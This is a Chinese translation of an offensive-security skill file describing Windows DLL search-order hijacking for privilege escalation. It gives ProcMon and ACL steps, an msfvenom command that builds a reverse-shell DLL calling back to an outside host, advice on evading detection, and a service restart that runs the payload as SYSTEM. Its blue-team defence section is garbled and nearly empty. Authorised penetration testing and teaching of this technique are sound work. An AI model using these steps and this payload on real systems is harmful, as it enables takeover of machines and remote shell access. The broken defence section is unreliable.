---
name: dll-hijacking-privesc
title: 用于权限提升的 DLL 劫持
description: 通过 DLL 加载顺序劫持利用本地系统。本技能详细说明如何识别 Windows 上不安全地加载动态链接库（DLL）的应用，以及如何用恶意 DLL 替换合法 DLL，以实现权限提升或持久访问。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [windows, privesc, dll-hijacking, local-privilege-escalation, procmon]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/privilege-escalation/dll-hijacking-privesc/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 用于权限提升的 DLL 劫持

## 使用场景
- 在 Windows 本地权限提升阶段。
- 当以高权限运行的应用（如服务）尝试加载缺失的 DLL，且其解析的目录对当前低权限用户可写时。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：查找缺失的 DLL（ProcMon）

你可以使用 Sysinternals Process Monitor（ProcMon）找到存在漏洞的进程。

```text
# 概念：过滤 ProcMon 事件 1. 打开 ProcMon 并设置以下过滤器：
   - "Result" 为 "NAME NOT FOUND"
   - "Path" 以 ".dll" 结尾
2. 启动一个应用或重启一个服务。
3. 观察进程查找在其主目录中不存在的 DLL。
```

### 阶段 2：验证可写目录

一旦观察到某应用尝试从 `C:\Software\bin\missing.dll` 这样的路径加载 `missing.dll`，请验证你的低权限用户能否写入 `C:\Software\bin\`。

```powershell
# 使用访问控制列表（ACL）检查文件夹权限
Get-Acl -Path "C:\Software\bin" | Format-List
# 查找 "BUILTIN\Users: Allow Write" 或类似规则。
```

### 阶段 3：制作恶意 DLL

创建一个恶意 DLL，实现所需的 Payload（例如执行反弹 Shell 或将用户添加到本地管理员组）。

```bash
# msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f dll -o missing.dll
```
*注意：为规避检测，通常更倾向于在 Visual Studio 中使用 C/C++ 生成原始 DLL Payload，以确保 `DllMain` 成功附加。*

### 阶段 4：劫持与执行

1. 将生成的 `missing.dll` 放入可写的应用目录（`C:\Software\bin\`）。
2. 触发该应用或服务。如果是服务，你需要重启它的权限（或者如果它随启动运行，则重启机器）。

```powershell
# Restart-Service -Name VulnerableAppService
```

3. 当服务启动时（以 `NT AUTHORITY\SYSTEM` 身份），它会盲目加载并执行你的 DLL。

#### 决策点 🔀
```mermaid
flowchart TD
    A[ProcMon Enumeration ] --> B[Identify "NAME NOT FOUND" DLL ]
    B --> C{Directory Writable? }
    C -->|Yes| D[Craft Malicious DLL ]
    C -->|No| E[Check Next Target / Phantom DLLs ]
    D --> F[Place DLL in Path ]}
    F --> G[Reboot or Restart Service ]
    G --> H[Payload Executes as System ]
```

## 🔵 蓝队检测与防御
- **强制安全 DLL 搜索模式**：**严格的目录权限**：**代码签名完整性**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Dll Hijacking Privesc — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Mitre ATT&CK：[劫持执行流：DLL 搜索顺序劫持](https://attack.mitre.org/techniques/T1574/001/)
- WADComs：[DLL 劫持](https://wadcoms.github.io/wadcoms/Procmon-DLL-Hijacking/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/privilege-escalation/dll-hijacking-privesc/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
